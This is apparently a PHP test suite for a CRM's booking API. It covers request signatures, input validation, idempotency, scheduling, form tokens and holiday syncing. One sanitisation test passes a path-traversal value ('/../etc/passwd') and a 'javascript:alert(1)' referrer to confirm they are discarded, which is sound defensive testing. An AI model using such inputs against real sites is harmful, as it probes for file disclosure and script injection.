// api_firma_canonica(), api_firma(), api_firma_coincide() (api.php).
echo "== API v1: firma de los pedidos ==\n";
// Vectores fijos: la web (public/api/_crm.php) tiene que llegar a los mismos
// valores. Si alguno de los dos lados cambia el texto que se firma, falla acá
// antes que en producción con un 401 que nadie entiende.
$sec  = 'secreto-de-prueba-0123456789abcdef';
$ts   = '1793709000';
$ruta = '/crm-pruebas/api/v1/reserva';
$body = '{"tipo":"diagnostico"}';
$idem = 'web-0123456789abcdef0123456789abcdef01234567';
$iph  = str_repeat('ab', 32);
eq('texto canónico: hora, método, ruta, idempotencia, hash de IP y cuerpo separados por saltos',
   api_firma_canonica($ts, 'post', $ruta, $idem, $iph, $body),
   "1793709000\nPOST\n/crm-pruebas/api/v1/reserva\n$idem\n$iph\n{\"tipo\":\"diagnostico\"}");
eq('vector fijo POST', api_firma($sec, $ts, 'POST', $ruta, $idem, $iph, $body),
   '47924e27c99926de0277e17806be3d16f4e83f5241b26535469e4c4d829e511c');
eq('vector fijo GET (con la consulta, sin cabeceras de escritura y sin cuerpo)',
   api_firma($sec, $ts, 'GET', '/crm/api/v1/disponibilidad?tipo=diagnostico&vendedor=bsierra&desde=2026-11-02&hasta=2026-11-15', '', '', ''),
   'fce30eb9840e1593f0efd48f878fdc96487f69b7ffe28928eae4808226562b8a');
$firmaOk = api_firma($sec, $ts, 'POST', $ruta, $idem, $iph, $body);
$coincide = static fn(string $s, string $t, string $m, string $r, string $i, string $h, string $b, string $f): bool
    => api_firma_coincide($s, $t, $m, $r, $i, $h, $b, $f);
ok('firma válida: se acepta', $coincide($sec, $ts, 'POST', $ruta, $idem, $iph, $body, $firmaOk));
ok('firma en mayúsculas: también (es hexadecimal)', $coincide($sec, $ts, 'POST', $ruta, $idem, $iph, $body, strtoupper($firmaOk)));
ok('cuerpo alterado en un byte: se rechaza', !$coincide($sec, $ts, 'POST', $ruta, $idem, $iph, '{"tipo":"diagnostic0"}', $firmaOk));
ok('otra clave de idempotencia: se rechaza (no se puede reenviar como pedido nuevo)',
   !$coincide($sec, $ts, 'POST', $ruta, $idem . 'x', $iph, $body, $firmaOk));
ok('otro hash de IP: se rechaza (no se puede esquivar el límite por visitante)',
   !$coincide($sec, $ts, 'POST', $ruta, $idem, str_repeat('cd', 32), $body, $firmaOk));
ok('la firma de pruebas no sirve en producción', !$coincide($sec, $ts, 'POST', '/crm/api/v1/reserva', $idem, $iph, $body, $firmaOk));
ok('ni para otro recurso', !$coincide($sec, $ts, 'POST', '/crm-pruebas/api/v1/entrada', $idem, $iph, $body, $firmaOk));
ok('ni con otro método', !$coincide($sec, $ts, 'GET', $ruta, $idem, $iph, $body, $firmaOk));
ok('ni con otra hora', !$coincide($sec, '1793709001', 'POST', $ruta, $idem, $iph, $body, $firmaOk));
ok('ni con otro secreto', !$coincide($sec . 'x', $ts, 'POST', $ruta, $idem, $iph, $body, $firmaOk));
ok('sin secreto no hay firma que valga',
   !$coincide('', $ts, 'POST', $ruta, $idem, $iph, $body, api_firma('', $ts, 'POST', $ruta, $idem, $iph, $body)));
ok('una firma que no es hexadecimal se rechaza', !$coincide($sec, $ts, 'POST', $ruta, $idem, $iph, $body, str_repeat('z', 64)));
ok('una firma recortada se rechaza', !$coincide($sec, $ts, 'POST', $ruta, $idem, $iph, $body, substr($firmaOk, 0, 63)));

// api_hora_valida(): el reloj del pedido puede diferir ±300 s, ni uno más.
$ahora = 1793709000;
ok('hora actual: válida',             api_hora_valida((string)$ahora, $ahora));
ok('hace 300 s: todavía válida',      api_hora_valida((string)($ahora - 300), $ahora));
ok('hace 301 s: vencida',             !api_hora_valida((string)($ahora - 301), $ahora));
ok('301 s en el futuro: rechazada',   !api_hora_valida((string)($ahora + 301), $ahora));
ok('sin hora: rechazada',             !api_hora_valida('', $ahora));
ok('con decimales: rechazada',        !api_hora_valida($ahora . '.5', $ahora));
ok('en milisegundos: rechazada',      !api_hora_valida($ahora . '000', $ahora));

// api_validar_entrada() (api.php): lo que manda la web, campo por campo.
// $cuerpo() arma un pedido válido de reserva; $cambios se mezcla encima y
// $sacar quita claves con notación «persona.nombre».
echo "== API v1: validación de lo que manda la web ==\n";
$cuerpo = static function (array $cambios = [], array $sacar = []): array {
    $j = array_replace_recursive([
        'tipo'     => 'diagnostico',
        'vendedor' => 'bsierra',
        'inicio'   => '2026-11-03T09:30:00-03:00',
        'persona'  => [
            'nombre'   => 'Juana Prueba',
            'empresa'  => 'Empresa de Prueba SRL',
            'email'    => '  BSierra@Intellihelp.tech ',
            'telefono' => '+54 11 5555-0000',
            'servicio' => 'Soporte IT, mesa de ayuda u outsourcing IT',
            'mensaje'  => "Hola\r\nnecesitamos ayuda\x07",
        ],
        'consentimiento' => [
            'aceptado' => true,
            'fecha'    => date('c'),
            'version'  => 'web-2026-11',
            'texto'    => 'Acepto que Intellihelp use estos datos para responder mi consulta y coordinar la reunión, según el aviso de privacidad.',
        ],
        'novedades' => false,
        'origen'    => [
            'pagina' => '/diagnostico/', 'canal' => 'Google Ads',
            'utm_source' => 'google', 'utm_medium' => 'cpc', 'utm_campaign' => 'diagnostico-it',
            'utm_term' => '', 'utm_content' => '', 'gclid' => 'Cj0KCQ_prueba-1', 'li_fat_id' => '',
            'referrer' => 'https://www.google.com/', 'landing' => '/servicios/soporte-it/', 'visitas_landing' => 2,
        ],
    ], $cambios);
    foreach ($sacar as $ruta) {
        $partes = explode('.', $ruta);
        if (count($partes) === 1) { unset($j[$partes[0]]); } else { unset($j[$partes[0]][$partes[1]]); }
    }
    return $j;
};
// Atajo: sólo el arreglo de errores ([1]) de la validación.
$errores = static fn(array $j, bool $reserva = true): array => api_validar_entrada($j, $reserva)[1];

[$limpio, $err] = api_validar_entrada($cuerpo(), true);
eq('un pedido correcto no tiene errores', $err, []);
eq('el correo se normaliza a minúsculas y sin espacios', $limpio['email'], 'bsierra@intellihelp.tech');
eq('el mensaje pierde los caracteres de control y unifica los saltos', $limpio['mensaje'], "Hola\nnecesitamos ayuda");
eq('el inicio ISO se lee en segundos', $limpio['inicio'], (new DateTimeImmutable('2026-11-03T09:30:00-03:00'))->getTimestamp());
eq('el inicio también puede venir en segundos', api_validar_entrada($cuerpo(['inicio' => 1793709000]), true)[0]['inicio'], 1793709000);
eq('del consentimiento se guarda la huella del texto, no el texto',
   $limpio['consentimiento_hash'], hash('sha256', 'Acepto que Intellihelp use estos datos para responder mi consulta y coordinar la reunión, según el aviso de privacidad.'));
eq('y la versión aceptada', $limpio['consentimiento_version'], 'web-2026-11');
eq('el origen llega entero', [$limpio['origen']['pagina'], $limpio['origen']['canal'], $limpio['origen']['utm_campaign'], $limpio['origen']['visitas_landing']],
   ['/diagnostico/', 'Google Ads', 'diagnostico-it', 2]);
eq('novedades por defecto: no', api_validar_entrada($cuerpo([], ['novedades']), true)[0]['novedades'], false);

ok('campo desconocido arriba: error', isset($errores($cuerpo(['extra' => 1]))['extra']));
ok('campo desconocido en persona: error', isset($errores($cuerpo(['persona' => ['cargo' => 'Gerente']]))['persona.cargo']));
ok('campo desconocido en consentimiento: error', isset($errores($cuerpo(['consentimiento' => ['ip' => '1.2.3.4']]))['consentimiento.ip']));
ok('una consulta no acepta los campos de la reserva', isset($errores($cuerpo(), false)['tipo']));
eq('una consulta sin los campos de la reserva pasa', $errores($cuerpo([], ['tipo', 'vendedor', 'inicio']), false), []);
ok('sin persona: error', isset($errores($cuerpo([], ['persona']))['persona']));
ok('nombre de una letra: error', isset($errores($cuerpo(['persona' => ['nombre' => 'J']]))['nombre']));
ok('nombre sin letras: error', isset($errores($cuerpo(['persona' => ['nombre' => '12345']]))['nombre']));
ok('nombre en dos líneas: error', isset($errores($cuerpo(['persona' => ['nombre' => "Juana\nPrueba"]]))['nombre']));
ok('nombre que no es texto: error', isset($errores($cuerpo(['persona' => ['nombre' => ['Juana']]]))['nombre']));
ok('sin empresa: error (es obligatoria desde la web)', isset($errores($cuerpo(['persona' => ['empresa' => '']]))['empresa']));
ok('empresa de más de 200: error', isset($errores($cuerpo(['persona' => ['empresa' => str_repeat('a', 201)]]))['empresa']));
ok('correo inválido: error', isset($errores($cuerpo(['persona' => ['email' => 'juana@']]))['email']));
ok('correo de más de 190: error', isset($errores($cuerpo(['persona' => ['email' => str_repeat('a', 185) . '@ab.com']]))['email']));
ok('teléfono con letras: error', isset($errores($cuerpo(['persona' => ['telefono' => 'llamame']]))['telefono']));
eq('teléfono vacío: vale (es opcional)', $errores($cuerpo(['persona' => ['telefono' => '']])), []);
ok('servicio de más de 120: error', isset($errores($cuerpo(['persona' => ['servicio' => str_repeat('s', 121)]]))['servicio']));
ok('mensaje de más de 3000: error', isset($errores($cuerpo(['persona' => ['mensaje' => str_repeat('m', 3001)]]))['mensaje']));
eq('mensaje de 3000 justos: vale', $errores($cuerpo(['persona' => ['mensaje' => str_repeat('m', 3000)]])), []);
ok('sin aceptar el consentimiento: error', isset($errores($cuerpo(['consentimiento' => ['aceptado' => false]]))['consentimiento']));
ok('«true» como texto no es aceptar', isset($errores($cuerpo(['consentimiento' => ['aceptado' => 'true']]))['consentimiento']));
ok('sin versión del texto aceptado: error', isset($errores($cuerpo(['consentimiento' => ['version' => 'X']]))['consentimiento.version']));
ok('consentimiento de hace dos días: error',
   isset($errores($cuerpo(['consentimiento' => ['fecha' => date('c', time() - 2 * 86400)]]))['consentimiento.fecha']));
ok('consentimiento sin fecha: error', isset($errores($cuerpo([], ['consentimiento.fecha']))['consentimiento.fecha']));
ok('novedades que no es booleano: error', isset($errores($cuerpo(['novedades' => 'si']))['novedades']));
ok('reserva sin inicio: error', isset($errores($cuerpo([], ['inicio']))['inicio']));
ok('inicio sin zona horaria: error (no se adivina)', isset($errores($cuerpo(['inicio' => '2026-11-03 09:30']))['inicio']));
ok('tipo con espacios o mayúsculas: error', isset($errores($cuerpo(['tipo' => 'Diag Nostico']))['tipo']));
ok('vendedor con espacios: error', isset($errores($cuerpo(['vendedor' => 'Carlos Baldelli']))['vendedor']));

// El origen nunca hace fallar el pedido: lo raro se guarda vacío.
[$lo, $eo] = api_validar_entrada($cuerpo(['origen' => [
    'pagina' => '/../etc/passwd', 'landing' => '//otro.sitio/x', 'canal' => "Google\nAds",
    'referrer' => 'javascript:alert(1)', 'gclid' => 'con espacios', 'visitas_landing' => 1000,
    'desconocido' => 'x',
]]), true);
eq('un origen raro no genera errores', $eo, []);
eq('página con «..»: vacía', $lo['origen']['pagina'], '');
eq('landing con «//»: vacía', $lo['origen']['landing'], '');
eq('canal en dos líneas: vacío', $lo['origen']['canal'], '');
eq('referrer que no es http(s): vacío', $lo['origen']['referrer'], '');
eq('gclid con espacios: vacío', $lo['origen']['gclid'], '');
eq('visitas fuera de rango: sin dato', $lo['origen']['visitas_landing'], null);
ok('las claves de origen desconocidas se ignoran', !array_key_exists('desconocido', $lo['origen']));

// api_cuerpo_hash(): la huella del cuerpo no depende del orden de las claves
// ni del espaciado. api_respuesta_guardable() / api_previa_respuesta(): qué
// se contesta cuando llega otra vez una clave de idempotencia ya vista.
echo "== API v1: idempotencia (la misma reserva no se toma dos veces) ==\n";
$h1 = api_cuerpo_hash(json_decode('{"b":1,"a":{"y":2,"x":[1,2]}}', true));
$h2 = api_cuerpo_hash(json_decode("{ \"a\" : { \"x\" : [1, 2], \"y\" : 2 }, \"b\" : 1 }", true));
eq('el mismo pedido con otro orden y espaciado da la misma huella', $h1, $h2);
ok('otro contenido, otra huella', $h1 !== api_cuerpo_hash(json_decode('{"b":1,"a":{"y":3,"x":[1,2]}}', true)));
ok('el orden de una lista sí importa', $h1 !== api_cuerpo_hash(json_decode('{"b":1,"a":{"y":2,"x":[2,1]}}', true)));

$guardada = api_respuesta_guardable(201, ['ok' => true, 'repetida' => false, 'entrada_id' => 128,
                                          'reserva' => ['id' => 57, 'estado' => 'confirmada']]);
[$c, $dat] = api_previa_respuesta(['id' => 128, 'cuerpo_hash' => $h1, 'estado' => 'ok', 'respuesta' => $guardada], $h1);
eq('reintento de un pedido ya resuelto: 200', $c, 200);
eq('con la respuesta original', [$dat['entrada_id'], $dat['reserva']['id']], [128, 57]);
eq('marcada como repetida', $dat['repetida'], true);
[$c, $dat] = api_previa_respuesta(['id' => 128, 'cuerpo_hash' => $h1, 'estado' => 'procesando', 'respuesta' => null], $h1);
eq('reintento mientras se procesa: 409 en_proceso', [$c, $dat['error']], [409, 'en_proceso']);
[$c, $dat] = api_previa_respuesta(['id' => 128, 'cuerpo_hash' => $h1, 'estado' => 'ok', 'respuesta' => $guardada], hash('sha256', 'otro'));
eq('misma clave con otro pedido: 409 idempotencia_reusada', [$c, $dat['error']], [409, 'idempotencia_reusada']);
[$c, $dat] = api_previa_respuesta(['id' => 128, 'cuerpo_hash' => $h1, 'estado' => 'ok', 'respuesta' => null], $h1);
eq('resuelta pero sin la respuesta guardada: 200 igual', [$c, $dat['repetida'], $dat['entrada_id']], [200, true, 128]);
$descartada = api_respuesta_guardable(200, ['ok' => true, 'repetida' => true, 'entrada_id' => 90]);
[$c, $dat] = api_previa_respuesta(['id' => 129, 'cuerpo_hash' => $h1, 'estado' => 'descartada', 'respuesta' => $descartada], $h1);
eq('reintento de una consulta duplicada: la misma respuesta', [$c, $dat['entrada_id']], [200, 90]);

// empresa_clave() (crm.php): la clave para no duplicar empresas («ACME S.A.»
// y «Acme SA» son la misma). email_dominio_corporativo(): sólo los dominios
// propios sirven para asociar una empresa. entrada_web_resumen() y
// entrada_web_vencimiento() (crm.php): la línea de origen y el plazo de
// respuesta en días hábiles. ip_hash(): la IP con sal de la instalación.
echo "== Empresas y correos que llegan desde la web ==\n";
eq('«ACME S.A.» → acme', empresa_clave('ACME S.A.'), 'acme');
eq('«Acme SA» → acme', empresa_clave('Acme SA'), 'acme');
eq('«acme, s. a.» → acme', empresa_clave('acme, s. a.'), 'acme');
eq('«Sasa SRL» no se confunde con «Sa»', empresa_clave('Sasa SRL'), 'sasa');
eq('una empresa que se llama «Sa» sigue siendo «sa»', empresa_clave('Sa'), 'sa');
eq('«Distribuidora del Sur S.A.I.C.»', empresa_clave('Distribuidora del Sur S.A.I.C.'), 'distribuidora del sur');
eq('acentos y mayúsculas no cuentan', empresa_clave('Café Martínez S.R.L.'), 'cafe martinez');
eq('casilla gratuita: sin dominio', email_dominio_corporativo('juana@gmail.com'), null);
eq('casilla de proveedor de internet: sin dominio', email_dominio_corporativo('juana@fibertel.com.ar'), null);
eq('correo corporativo: su dominio', email_dominio_corporativo('Juana@Empresa-Prueba.com.ar'), 'empresa-prueba.com.ar');
eq('correo inválido: sin dominio', email_dominio_corporativo('juana@'), null);
eq('dominio reservado para ejemplos: sin dominio', email_dominio_corporativo('juana.prueba@example.com'), null);
eq('dominio de prueba: sin dominio', email_dominio_corporativo('juana@empresa.test'), null);
eq('un dominio que sólo se parece a example: es corporativo', email_dominio_corporativo('juana@myexample.com'), 'myexample.com');
eq('la línea de origen para el CRM',
   entrada_web_resumen(['pagina' => '/diagnostico/', 'canal' => 'Google Ads', 'utm_source' => 'google',
                        'utm_medium' => 'cpc', 'utm_campaign' => 'diagnostico-it', 'visitas_landing' => 2]),
   'Llegó desde /diagnostico/ · canal Google Ads · campaña diagnostico-it (google / cpc) · segunda visita a la landing');
eq('sin datos de origen dice al menos que vino de la web', entrada_web_resumen([]), 'Llegó desde la web');
eq('consulta del viernes: se contesta el lunes a las 12',
   entrada_web_vencimiento(strtotime('2026-10-30 15:00:00')), '2026-11-02 12:00:00');
eq('consulta del miércoles: el jueves a las 12',
   entrada_web_vencimiento(strtotime('2026-10-28 09:00:00')), '2026-10-29 12:00:00');
$ipH = ip_hash('190.2.3.4');
ok('la IP se guarda como hash de 64 hex', is_string($ipH) && preg_match('/^[0-9a-f]{64}$/', $ipH) === 1);
ok('y no es el SHA-256 pelado (lleva el secreto de la instalación)', $ipH !== hash('sha256', '190.2.3.4'));
eq('sin IP no hay hash', ip_hash(''), null);

// agenda_ventana(), agenda_slots_dia() (agenda.php) y el token antispam del
// formulario público (agenda_form_token / agenda_form_token_valido).
echo "== Agenda: ventana, horarios y token del formulario ==\n";
$tipoP = ['id' => 7, 'zona_horaria' => 'America/Argentina/Buenos_Aires', 'ventana_dias' => 21,
          'duracion_min' => 30, 'margen_min' => 15, 'aviso_min_horas' => 2];
$lunes10 = (new DateTimeImmutable('2026-11-02 10:00:00', new DateTimeZone('America/Argentina/Buenos_Aires')))->getTimestamp();
[$tMin, $tMax, $fechas] = agenda_ventana($tipoP, '2026-11-02', '2026-11-04', $lunes10);
eq('tres días pedidos, tres días', $fechas, ['2026-11-02', '2026-11-03', '2026-11-04']);
eq('la consulta a Google llega al FINAL del último día (antes cortaba al comienzo)', $tMax,
   (new DateTimeImmutable('2026-11-05 00:00:00', new DateTimeZone('America/Argentina/Buenos_Aires')))->getTimestamp());
eq('y no empieza antes de ahora', $tMin, $lunes10);
[, , $fechas] = agenda_ventana($tipoP, '2026-10-01', '2026-11-03', $lunes10);
eq('un «desde» pasado arranca hoy', $fechas[0] ?? null, '2026-11-02');
[, , $fechas] = agenda_ventana(['ventana_dias' => 90] + $tipoP, '2026-11-02', '2027-02-01', $lunes10);
eq('nunca más de 31 días por consulta', count($fechas), 31);
[, , $fechas] = agenda_ventana($tipoP, '2026-11-02', '2027-02-01', $lunes10);
eq('ni más allá de la ventana del tipo', end($fechas), '2026-11-23');
[, , $fechas] = agenda_ventana($tipoP, '2026-11-05', '2026-11-03', $lunes10);
eq('rango invertido: ningún día', $fechas, []);

$zBA = new DateTimeZone('America/Argentina/Buenos_Aires');
$hBA = static fn(string $h): int => (new DateTimeImmutable('2026-11-03 ' . $h, $zBA))->getTimestamp();
$slots = agenda_slots_dia('2026-11-03', [['09:00', '12:00']], 1800, 900, 0, [[$hBA('10:00'), $hBA('10:30')]], $zBA);
eq('con una reunión de 10 a 10:30 y 15 min de margen quedan 9, 11 y 11:30',
   $slots, [$hBA('09:00'), $hBA('11:00'), $hBA('11:30')]);
$slots = agenda_slots_dia('2026-11-03', [['09:00', '12:00']], 1800, 900, $hBA('11:00'), [[$hBA('10:00'), $hBA('10:30')]], $zBA);
eq('la antelación mínima saca los de antes', $slots, [$hBA('11:00'), $hBA('11:30')]);
eq('la reunión entera tiene que entrar en la franja',
   agenda_slots_dia('2026-11-03', [['09:00', '10:15']], 1800, 0, 0, [], $zBA), [$hBA('09:00'), $hBA('09:30')]);
$mx = agenda_slots_dia('2026-11-03', [['09:00', '09:30']], 1800, 0, 0, [], 'America/Mexico_City');
eq('el horario se lee en la zona del vendedor', $mx, [(new DateTimeImmutable('2026-11-03 09:00', new DateTimeZone('America/Mexico_City')))->getTimestamp()]);
eq('una fecha mal escrita no da horarios', agenda_slots_dia('2026-02-30', [['09:00', '12:00']], 1800, 0, 0, [], $zBA), []);

// Arma un token con hora y nonce elegidos, firmado igual que el real, para
// probar los vencimientos sin esperar.
$tokenCon = static function (int $tipoId, int $ts, string $uso = 'reservar', string $nonce = '0123456789abcdef'): string {
    return $tipoId . '.' . $ts . '.' . $nonce . '.'
         . hash_hmac('sha256', 'agenda-form|' . $uso . '|' . $tipoId . '|' . $ts . '|' . $nonce, crm_secret());
};
$m = null;
ok('token recién generado: demasiado rápido para una persona', !agenda_form_token_valido(agenda_form_token(7), 7, $m) && $m === 'rapido');
ok('token de hace 10 s: válido', agenda_form_token_valido($tokenCon(7, time() - 10), 7, $m));
ok('token de hace más de 2 h: vencido', !agenda_form_token_valido($tokenCon(7, time() - 7201), 7, $m) && $m === 'vencido');
$bueno    = $tokenCon(7, time() - 10);
$alterado = substr($bueno, 0, -1) . (substr($bueno, -1) === 'f' ? 'e' : 'f');
ok('token alterado: inválido', !agenda_form_token_valido($alterado, 7, $m) && $m === 'invalido');
ok('token de otro tipo de reunión: inválido', !agenda_form_token_valido($tokenCon(8, time() - 10), 7, $m) && $m === 'invalido');
ok('el de cancelar no sirve para reservar', !agenda_form_token_valido($tokenCon(7, time() - 10, 'cancelar'), 7, $m));
ok('basura: inválido', !agenda_form_token_valido('hola', 7, $m) && $m === 'invalido');
$viejo = 7 . '.' . (time() - 10) . '.' . hash_hmac('sha256', 'agenda-form|reservar|7|' . (time() - 10), crm_secret());
ok('el formato de antes (sin número al azar): inválido', !agenda_form_token_valido($viejo, 7, $m) && $m === 'invalido');
$t1 = agenda_form_token(7);
$t2 = agenda_form_token(7);
ok('dos tokens del mismo segundo son distintos (cada uno sirve una vez)', $t1 !== $t2);
$otroNonce = $tokenCon(7, time() - 10, 'reservar', 'fedcba9876543210');
$cambiado  = implode('.', array_replace(explode('.', $otroNonce), [2 => '0123456789abcdef']));
ok('cambiar el número al azar invalida la firma', !agenda_form_token_valido($cambiado, 7, $m) && $m === 'invalido');

// agenda_coberturas_leer() / agenda_cobertura_del_dia(): el JSON del ajuste
// agenda_coberturas, con entradas rotas que tienen que descartarse.
echo "== Agenda: cobertura por vacaciones ==\n";
$cobJson = json_encode([
    ['tipo_id' => 4, 'usuario_id' => 4, 'desde' => '2026-11-09', 'hasta' => '2026-11-24'],
    ['tipo_id' => 9, 'usuario_id' => 5, 'desde' => '2026-11-01', 'hasta' => '2026-11-30'],
    ['tipo_id' => 4, 'usuario_id' => 0, 'desde' => '2026-12-01', 'hasta' => '2026-12-05'],
    ['tipo_id' => 4, 'usuario_id' => 6, 'desde' => '2026-12-10', 'hasta' => '2026-12-01'],
    ['tipo_id' => 4, 'usuario_id' => 6, 'desde' => '10/12/2026', 'hasta' => '2026-12-20'],
    'basura',
]);
$cob = agenda_coberturas_leer($cobJson, 4);
eq('sólo las coberturas válidas de ese tipo', $cob, [['usuario_id' => 4, 'desde' => '2026-11-09', 'hasta' => '2026-11-24']]);
eq('ajuste vacío o roto: ninguna cobertura', [agenda_coberturas_leer('', 4), agenda_coberturas_leer('{x', 4)], [[], []]);
eq('el día antes de las vacaciones atiende el dueño', agenda_cobertura_del_dia($cob, '2026-11-08'), null);
eq('el primer día cubre otro', agenda_cobertura_del_dia($cob, '2026-11-09'), 4);
eq('el último día también (las fechas van incluidas)', agenda_cobertura_del_dia($cob, '2026-11-24'), 4);
eq('el día después vuelve solo al dueño', agenda_cobertura_del_dia($cob, '2026-11-25'), null);

// Lógica pura de feriados.php: parseo de la fuente, plan de sincronización
// (insertar/actualizar/borrar), jurisdicciones y cuándo toca sincronizar.
// $calendario(año, cambios) devuelve un calendario oficial de juguete con 14
// feriados; un cambio null quita la fecha.
echo "== Feriados: calendario oficial, trasladables, regionales y fuente caída ==\n";
// El formato es el de https://api.argentinadatos.com/v1/feriados/<año>.
$calendario = static function (int $a, array $cambios = []): array {
    $base = [
        "$a-01-01" => ['Año nuevo', 'inamovible'],          "$a-02-16" => ['Carnaval', 'inamovible'],
        "$a-02-17" => ['Carnaval', 'inamovible'],           "$a-03-24" => ['Día Nacional de la Memoria por la Verdad y la Justicia', 'inamovible'],
        "$a-04-02" => ['Día del Veterano y de los Caídos en la Guerra de Malvinas', 'inamovible'],
        "$a-04-03" => ['Viernes Santo', 'inamovible'],      "$a-05-01" => ['Día del Trabajador', 'inamovible'],
        "$a-05-25" => ['Día de la Revolución de Mayo', 'inamovible'],
        "$a-06-20" => ['Paso a la Inmortalidad del General Manuel Belgrano', 'inamovible'],
        "$a-07-09" => ['Día de la Independencia', 'inamovible'],
        "$a-11-20" => ['Día de la Soberanía Nacional', 'trasladable'],
        "$a-12-07" => ['Puente turístico no laborable', 'puente'],
        "$a-12-08" => ['Día de la Inmaculada Concepción de María', 'inamovible'],
        "$a-12-25" => ['Navidad', 'inamovible'],
    ];
    foreach ($cambios as $f => $v) { if ($v === null) { unset($base[$f]); } else { $base[$f] = $v; } }
    $lista = [];
    foreach ($base as $f => [$n, $t]) { $lista[] = ['fecha' => $f, 'tipo' => $t, 'nombre' => $n]; }
    return $lista;
};
$of26 = feriados_parsear(json_encode($calendario(2026)), 2026);
eq('la respuesta de la fuente se lee por fecha', [count($of26), $of26['2026-12-08']['nombre'], $of26['2026-12-07']['tipo']],
   [14, 'Día de la Inmaculada Concepción de María', 'puente']);
eq('una respuesta que no es un calendario: null', [feriados_parsear('<html>Mantenimiento</html>', 2026), feriados_parsear('{"error":"x"}', 2026)], [null, null]);
eq('fechas de otro año, inválidas o sin nombre se descartan',
   array_keys(feriados_parsear(json_encode([['fecha' => '2027-01-01', 'nombre' => 'Año nuevo'], ['fecha' => '2026-02-30', 'nombre' => 'X'],
       ['fecha' => '2026-05-01', 'nombre' => ' '], ['fecha' => '2026-05-25', 'nombre' => 'Revolución', 'tipo' => 'raro']]), 2026)),
   ['2026-05-25']);
eq('un tipo desconocido queda como inamovible',
   feriados_parsear(json_encode([['fecha' => '2026-05-25', 'nombre' => 'Revolución', 'tipo' => 'raro']]), 2026)['2026-05-25']['tipo'], 'inamovible');
eq('dos feriados el mismo día: un solo día, con los dos nombres',
   feriados_parsear(json_encode([['fecha' => '2026-04-02', 'nombre' => 'Malvinas'], ['fecha' => '2026-04-02', 'nombre' => 'Jueves Santo']]), 2026)['2026-04-02']['nombre'],
   'Malvinas · Jueves Santo');

// Una fila de la tabla feriados tal como la devuelve la base.
$filaF = static fn(int $id, string $f, string $n, string $t = 'inamovible', string $o = 'auto', int $ig = 0): array
    => ['id' => $id, 'fecha' => $f, 'nombre' => $n, 'tipo' => $t, 'origen' => $o, 'ignorado' => $ig];
$plan = feriados_planificar($of26, []);
eq('base vacía: se agrega todo el calendario', count($plan['insertar']), 14);
$actuales = [$filaF(1, '2026-11-20', 'Día de la Soberanía Nacional', 'trasladable'), $filaF(2, '2026-12-25', 'Navidad')];
$movido = feriados_parsear(json_encode($calendario(2026, ['2026-11-20' => null, '2026-11-23' => ['Día de la Soberanía Nacional (20/11)', 'trasladable']])), 2026);
$plan = feriados_planificar($movido, $actuales);
ok('trasladable que se movió: la fecha nueva se agrega', isset($plan['insertar']['2026-11-23']));
eq('y la vieja se borra', array_keys($plan['borrar']), [1]);
ok('lo que no cambió no se toca', !isset($plan['actualizar'][2]) && !isset($plan['insertar']['2026-12-25']));
$plan = feriados_planificar(feriados_parsear(json_encode($calendario(2026, ['2026-12-25' => ['Navidad (Natividad del Señor)', 'inamovible']])), 2026), $actuales);
eq('si cambia el nombre, se actualiza', $plan['actualizar'][2]['nombre'] ?? null, 'Navidad (Natividad del Señor)');
$decreto = feriados_parsear(json_encode($calendario(2026, ['2026-11-09' => ['Visita del papa León XIV', 'inamovible']])), 2026);
ok('un feriado decretado en el año se agrega solo', isset(feriados_planificar($decreto, $actuales)['insertar']['2026-11-09']));
$plan = feriados_planificar($of26, [$filaF(5, '2026-12-08', 'Inmaculada', 'inamovible', 'manual'), $filaF(6, '2026-03-15', 'Aniversario', 'no_laborable', 'manual')]);
ok('uno cargado a mano no se pisa con el oficial', !isset($plan['actualizar'][5]) && !isset($plan['insertar']['2026-12-08']));
ok('ni se borra aunque no figure en el oficial', !isset($plan['borrar'][6]));
$plan = feriados_planificar($of26, [$filaF(7, '2026-12-07', 'Puente turístico no laborable', 'puente', 'auto', 1)]);
ok('un puente marcado «se trabaja» no vuelve a agregarse', !isset($plan['insertar']['2026-12-07']) && !isset($plan['borrar'][7]));
$plan = feriados_planificar(feriados_parsear(json_encode($calendario(2026, ['2026-12-07' => null])), 2026),
                            [$filaF(8, '2026-12-07', 'Puente turístico no laborable', 'puente')]);
eq('un puente que se deja sin efecto se quita', array_keys($plan['borrar']), [8]);

$filasJ = [
    ['fecha' => '2026-11-09', 'nombre' => 'Visita del papa', 'tipo' => 'no_laborable', 'jurisdiccion' => 'CABA', 'origen' => 'manual', 'ignorado' => 0],
    ['fecha' => '2026-07-06', 'nombre' => 'Día del Patrono', 'tipo' => 'no_laborable', 'jurisdiccion' => 'CB', 'origen' => 'manual', 'ignorado' => 0],
    ['fecha' => '2026-12-08', 'nombre' => 'Inmaculada (CABA)', 'tipo' => 'inamovible', 'jurisdiccion' => 'CABA', 'origen' => 'manual', 'ignorado' => 0],
    ['fecha' => '2026-12-08', 'nombre' => 'Inmaculada', 'tipo' => 'inamovible', 'jurisdiccion' => 'nacional', 'origen' => 'auto', 'ignorado' => 0],
    ['fecha' => '2026-12-07', 'nombre' => 'Puente', 'tipo' => 'puente', 'jurisdiccion' => 'nacional', 'origen' => 'auto', 'ignorado' => 1],
];
$rigen = feriados_aplicables($filasJ, 'CABA');
eq('en CABA rigen los nacionales y los de CABA, no los de Córdoba', array_keys($rigen), ['2026-11-09', '2026-12-08']);
eq('el mismo día nacional y regional: queda el nacional', $rigen['2026-12-08']['jurisdiccion'], 'nacional');
eq('con la oficina en Córdoba, el de Córdoba sí y el de CABA no', array_keys(feriados_aplicables($filasJ, 'CB')), ['2026-07-06', '2026-12-08']);
eq('la etiqueta de un regional dice dónde rige', feriado_etiqueta($rigen['2026-11-09']), 'Visita del papa (sólo Ciudad de Buenos Aires)');
eq('la de un nacional, sólo el nombre', feriado_etiqueta($rigen['2026-12-08']), 'Inmaculada');

// feriados_toca(ahora, sincronizado_en, ultimo_intento, hay_datos, es_cron).
$ah = strtotime('2026-11-08 10:00:00');
$hace = static fn(int $s): string => date('Y-m-d H:i:s', $ah - $s);
ok('nunca sincronizado: toca', feriados_toca($ah, '', '', false, false));
ok('sin datos del año: toca aunque se haya sincronizado', feriados_toca($ah, $hace(3600), $hace(3600), false, false));
ok('sincronizado hace una hora: no toca al vuelo', !feriados_toca($ah, $hace(3600), $hace(3600), true, false));
ok('con más de 24 h: toca', feriados_toca($ah, $hace(86400), $hace(86400), true, false));
ok('fuente caída hace 5 min: no se vuelve a probar (no se hace esperar a nadie)', !feriados_toca($ah, $hace(90000), $hace(300), true, false));
ok('ni aunque falten datos', !feriados_toca($ah, '', $hace(300), false, false));
